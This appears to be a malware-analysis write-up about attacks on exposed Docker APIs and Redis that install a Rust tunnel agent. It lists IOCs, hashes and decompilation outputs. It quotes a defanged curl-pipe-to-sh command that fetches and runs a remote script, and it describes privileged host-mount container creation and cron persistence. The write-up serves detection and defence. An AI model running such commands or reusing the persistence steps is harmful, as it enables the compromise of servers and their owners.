# 25 — Docker API → script `sh-v1.txt` → Rust agent `td` (tunnel/pool)

Captured on 2026-12-11 from origin `149.104.111[.]81`. The binaries are not in the repository.

## Chain
1. `POST /containers/create` with image `alpine`, `Privileged: true`, mount `/:/host`, `RestartPolicy: unless-stopped`.
2. Command: `curl -fsL -m180 hxxps://pub-9156483da38d45109355f96a7ae12cc1[.]r2[.]dev/sh-v1.txt | TD_PROJ=dk812 sh`.
3. The script picks the binary by `uname -m` (`agent-linux`, `-x86`, `-armv6`, `-armv7`, `-arm64`), with fallback `agent-linux-stable`; it downloads with python3, curl, wget or python2 (TLS without verification).
4. Copies it to `/var/tmp/.td-agent`, starts it with `--bypass`, adds a `*/2` cron entry (restarts it if the process is missing) and `@reboot`.
The script does not use the `/host` mount: host access is available but is not exploited in this script.

## Agent (Rust, not packed; not decompiled)
Indicators from strings:
- `bpool-9f3kx2m8v7q1z4c6.txt` on the same `r2[.]dev` bucket;
- `hxxps://td-pool-01.f1push-eino.workers[.]dev/pool` and `888317[.]xyz`;
- variables `TD_HOST`, `TD_PORT`, `TD_TUNPORT`, `TD_TUNPROTO`, `TD_WSGATE`, `TD_PROJ`; WSS transport; local ports `127.0.0.1:18445` and `:19443`.
From the strings it looks like a tunnel/proxy node that fetches the server list from a "pool": this is an inference, the protocol was not analyzed.

## Samples
| File | Bytes | SHA-256 |
|---|---:|---|
| `docker_agent-linux-armv6` | 1483972 | `139311d8ebe6ba75ae68e7500c0d5769516ec27380fb62e9733a4bf1d3794315` |
| `docker_agent-linux-x86` | 1602100 | `6bed2ead4f9c24b497827e708ee9012cd239ba9a8b11f8a6a12757b76925184d` |
| `docker_sh-v1.txt` | 2194 | `7b9f64927e03e0b72a5dc132c4ade2e9f4fadb9ffd25ad946ef4573959f4f18e` |
| `docker_agent-linux-armv7` | 1425016 | `947550f1e77b42163264e9dc1e4fb8c1276b3c17d331719da1198c9c0892bdc7` |
| `docker_agent-linux` | 1678000 | `a6678c9b8b0cecd48ff53eac3d0bbadfa2468d17131b792cb4b8d8909ff9c9d8` |
| `docker_agent-linux-arm64` | 1387952 | `ed45074a2ebe8e8a227c87951cb3699ef058885554dcd9b566db8554a90afe6a` |

## Detection
YARA rules in `yara/docker_td_agent.yar`; IOCs in `ioc_feeds/`.

## Update 2026-12-15: second operator with `agent.sh` script

On 2026-12-13 17:00 UTC a Docker API client from `94.183.208[.]26` made the container download `hxxp://94.183.208[.]26:9000/agent.sh` (with a token in the URL, not reproduced). The script differs from `sh-v1.txt`: same pattern (Docker API → script → agent), but a different server and a different agent.

| File | SHA-256 | Size |
|---|---|---|
| `84386bd86eff2f45_docker_agent.sh` | `84386bd86eff2f456a6fb82fe8194d27ab82c8327d4314ed634d23d97137f4b1` | 3158 B |

What the script does (305 lines, POSIX `sh`):
- **duplicate-instance check:** it iterates over `/proc/*/comm`; if it finds `dbus-kworker` with `94.183.208[.]26:9000` in the command line, it exits. The agent renames itself `dbus-kworker`;
- picks the architecture from `uname -m` (x86_64, aarch64, armv7/6/5, i686, mips, mipsel; on Windows with MSYS/Cygwin it downloads an `.exe`) and also tries alternative architectures;
- downloads `hxxp://94.183.208[.]26:443/a/<arch>` (URL signed with an expiry `exp` and a signature `sig`, not reproduced) with `wget`, `curl` or `busybox wget`, into `/tmp`, `/dev/shm`, `/var/tmp`, `$HOME` or the current folder; discards files under 40000 bytes;
- starts the agent with `--server 94.183.208[.]26:9000,94.183.208[.]26:443 --key <key> --ssh-pub "" --install --self-delete` (with `setsid`, `nohup` or directly). The 64-hex-character key is not reproduced.

The agent was not captured: the sensor received only the script. The server was not contacted.

## Decompilation

Ghidra 11.4.3 (headless, script `script/DecompileFiltered.java`), then `clean_c.py`: Ghidra WARNING comments and, where indicated, library functions were removed.

| File in `decompiled/` | Size | Contents |
|---|---:|---|
| `r2_agent_arm64.c.xz` | 777 KB | full Ghidra export |
| `r2_agent_arm64.function_index.tsv` | 154 KB | address, lines, name |
| `r2_agent_armv6.c.xz` | 674 KB | full Ghidra export |
| `r2_agent_armv6.function_index.tsv` | 73 KB | address, lines, name |
| `r2_agent_armv7.c.xz` | 682 KB | full Ghidra export |
| `r2_agent_armv7.function_index.tsv` | 73 KB | address, lines, name |
| `r2_agent_x64.c.xz` | 873 KB | full Ghidra export |
| `r2_agent_x64.function_index.tsv` | 88 KB | address, lines, name |
| `r2_agent_x86.c.xz` | 761 KB | full Ghidra export |
| `r2_agent_x86.function_index.tsv` | 86 KB | address, lines, name |

Static, stripped Rust agent: Ghidra does not recover the names, so the full export (compressed `.c.xz`) also includes the Rust standard library. The index lists the address, lines and name of each function.

## Redis variant (2026-12-19)

`90b7eb0757307aca_redis_fzrd` (638 B, SHA-256 `90b7eb0757307aca812d1991ff1229672d968d214fe796c687d5672913728047`): two cron lines injected via Redis. The first reports success to `94[.]183[.]208[.]26:80/hit` (with the victim's IP and port, expiry and signature); the second downloads `/agent.sh` (with expiry and signature) every minute from ports 443 and 80 of the same server, using `wget`, `curl` or `python3`, and executes it. It is the same C2 as the `agent.sh` already documented here: **the group now also uses Redis as a vector**.

## Update 2026-12-23: two builds of the Rust agent with different gateway hosts
Static analysis only (2026-12-23): no sample was executed and no server was contacted.

| File | Size | SHA-256 |
|---|---:|---|
| `53e444557dfc498a_redis_5736baae-78e2-42dd-ae9f-9e2e3aef8a68` | 1678192 B | `53e444557dfc498aff8ed4f7d35e37eb18ca3414884b3518269f6d51941f8eef` |
| `f1f015e6e681580f_redis_3aa2f3e6-3e13-4438-ba6f-74c604984737` | 1678192 B | `f1f015e6e681580fd9de4ed430b4201100525270a4ce2eba2e8a971d4d5d62a5` |

Two stripped `static-pie` x86-64 ELFs of 1,678,192 B, identical except for 32 bytes: the `@@TDHOST@@` field (a placeholder filled in by the attacker) contains `206[.]187[.]222[.]163` in one build and `td-gw-01[.]f1push-eino[.]workers[.]dev` in the other. Same code as the agent already described (`TD_*` variables, tunnel, `TDEDGE`, `td-gate.local`). The domain is a subdomain of the same Cloudflare Workers account `f1push-eino` as the already-known `td-pool-01` pool, so most likely the same operator. They arrived via Redis (file name with a UUID). Not decompiled.

IOCs: `206[.]187[.]222[.]163`, `td-gw-01[.]f1push-eino[.]workers[.]dev`.
